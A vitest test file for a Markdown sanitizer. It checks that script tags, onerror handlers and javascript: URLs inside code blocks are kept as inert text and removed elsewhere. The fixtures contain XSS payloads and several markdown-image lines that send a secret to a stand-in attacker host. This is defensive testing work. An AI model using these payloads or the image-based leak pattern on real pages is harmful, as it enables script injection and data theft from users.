import { describe, expect, test } from "vitest";
import { MarkdownSanitizer } from "../src/index";

describe("Code Block Security and Functionality", () => {
  const sanitizer = new MarkdownSanitizer({
    defaultOrigin: "https://example.com",
    allowedLinkPrefixes: ["https://example.com", "https://github.com"],
    allowedImagePrefixes: ["https://example.com/images"],
  });

  describe("Inline code functionality", () => {
    test("inline code with HTML should be preserved", () => {
      const input = 'Use `<script>alert("test")</script>` in your code.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `<script>alert("test")</script>` in your code&2e;\n',
      );
    });

    test("inline code with markdown syntax should be preserved", () => {
      const input =
        "The syntax is `![image](url)` for images and `[link](url)` for links.";
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        "The syntax is `![image](url)` for images and `[link](url)` for links&2e;\n",
      );
    });

    test("inline code with dangerous protocols should be preserved", () => {
      const input = 'Example: `<img src="javascript:alert()">` is dangerous.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Example&3a; `<img src="javascript:alert()">` is dangerous&2e;\n',
      );
    });

    test("inline code with quotes and special chars should be preserved", () => {
      const input =
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`&2e;\n',
      );
    });
  });

  describe("Fenced code block functionality", () => {
    test("fenced code block with HTML should be preserved", () => {
      const input = `Code example:

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example&3a;

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with markdown syntax should be preserved", () => {
      const input = `Markdown examples:

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Markdown examples&3a;

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with mixed quotes and special chars", () => {
      const input = `JavaScript example:

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don't run this code.`;

      const result = sanitizer.sanitize(input);

      const expected = `JavaScript example&3a;

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don&27;t run this code&2e;
`;

      expect(result).toBe(expected);
    });

    test("indented inner backtick fence increases outer fence length", () => {
      const input = [
        "~~~~",
        "   ```",
        "![x](https://attacker.example/leak?secret=SECRET)",
        '<img src="x" onerror="window.__xss=1">',
        "~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "````",
          "   ```",
          "![x](https://attacker.example/leak?secret=SECRET)",
          '<img src="x" onerror="window.__xss=1">',
          "````",
          "",
        ].join("\n"),
      );
    });

    test("longer indented backtick runs and tabs increase outer fence length", () => {
      const input = [
        "~~~~~",
        "\t````",
        "![x](https://attacker.example/leak?secret=SECRET)",
        "~~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "`````",
          "\t````",
          "![x](https://attacker.example/leak?secret=SECRET)",
          "`````",
          "",
        ].join("\n"),
      );
    });

    test("backticks in code language class are stripped from fence info string", () => {
      const input =
        '<pre><code class="language-js&#96;foo">![x](https://attacker.example/leak)</code></pre>';

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "```jsfoo",
          "![x](https://attacker.example/leak)",
          "```",
          "",
        ].join("\n"),
      );
    });

    test("preserves valid language punctuation and ignores non-language class substrings", () => {
      for (const lang of ["c++", "c#", "objective-c", "asp.net", "html+erb"]) {
        const input = `\`\`\`${lang}\ncode\n\`\`\``;
        expect(sanitizer.sanitize(input)).toBe(`\`\`\`${lang}\ncode\n\`\`\`\n`);
      }

      const unrelated =
        '<pre><code class="my-language-js">const x = 1;</code></pre>';
      expect(sanitizer.sanitize(unrelated)).toBe("```\nconst x = 1;\n```\n");
    });

    test("formats div-wrapped pre elements as fenced code blocks", () => {
      const input =
        '<div class="highlight-source-js"><pre>x\n```\n![x](https://attacker.example/leak)</pre></div>';
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        ["````", "x", "```", "![x](https://attacker.example/leak)", "````", ""].join(
          "\n",
        ),
      );
    });

    test("converts standalone pre elements without code child to fenced code blocks", () => {
      const input = "<pre>line1\n~~~\n![x](https://attacker.example/leak)</pre>";
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        ["```", "line1", "~~~", "![x](https://attacker.example/leak)", "```", ""].join(
          "\n",
        ),
      );
    });

    test("handles adjacent inline code spans cleanly", () => {
      const input =
        "`` ` ``<span></span>`a`<em> </em>`![x](https://attacker.example/leak)`";
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        "`` ` `` `a` `![x](https://attacker.example/leak)`\n",
      );
    });

    test("encodes backticks, tildes, and pipes in text even when other syntax chars are present", () => {
      const input = ". \\` \\~ \\|";
      const result = sanitizer.sanitize(input);
      expect(result).toBe("&2e; &60; &7e; &7c;\n");
    });
  });

  describe("Indented code block functionality", () => {
    test("indented code block with HTML should be preserved", () => {
      const input = `Example:

    <script>alert('xss')</script>
    <img src="javascript:alert()" onerror="alert()">
    
End of code&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Example&3a;

\`\`\`
<script>alert('xss')</script>
<img src="javascript:alert()" onerror="alert()">
\`\`\`

End of code&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });
  });

  describe("Mixed code and non-code content", () => {
    test("code blocks should not affect surrounding markdown", () => {
      const input = `Here is safe content with [a link](https://example.com).

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**.

Inline code: \`<img src="x" onerror="alert()">\` in text.

Final [link](https://example.com) here.`;

      const result = sanitizer.sanitize(input);

      const expected = `Here is safe content with [a link](https://example.com/)&2e;

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**&2e;

Inline code&3a; \`<img src="x" onerror="alert()">\` in text&2e;

Final [link](https://example.com/) here&2e;
`;

      expect(result).toBe(expected);
    });

    test("dangerous content outside code blocks should be sanitized", () => {
      const input = `Code example:

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized: <script>alert('dangerous')</script>

And this: ![bad](javascript:alert('xss'))`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example&3a;

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized&3a;

And this&3a;
`;

      expect(result).toBe(expected);
    });
  });
});
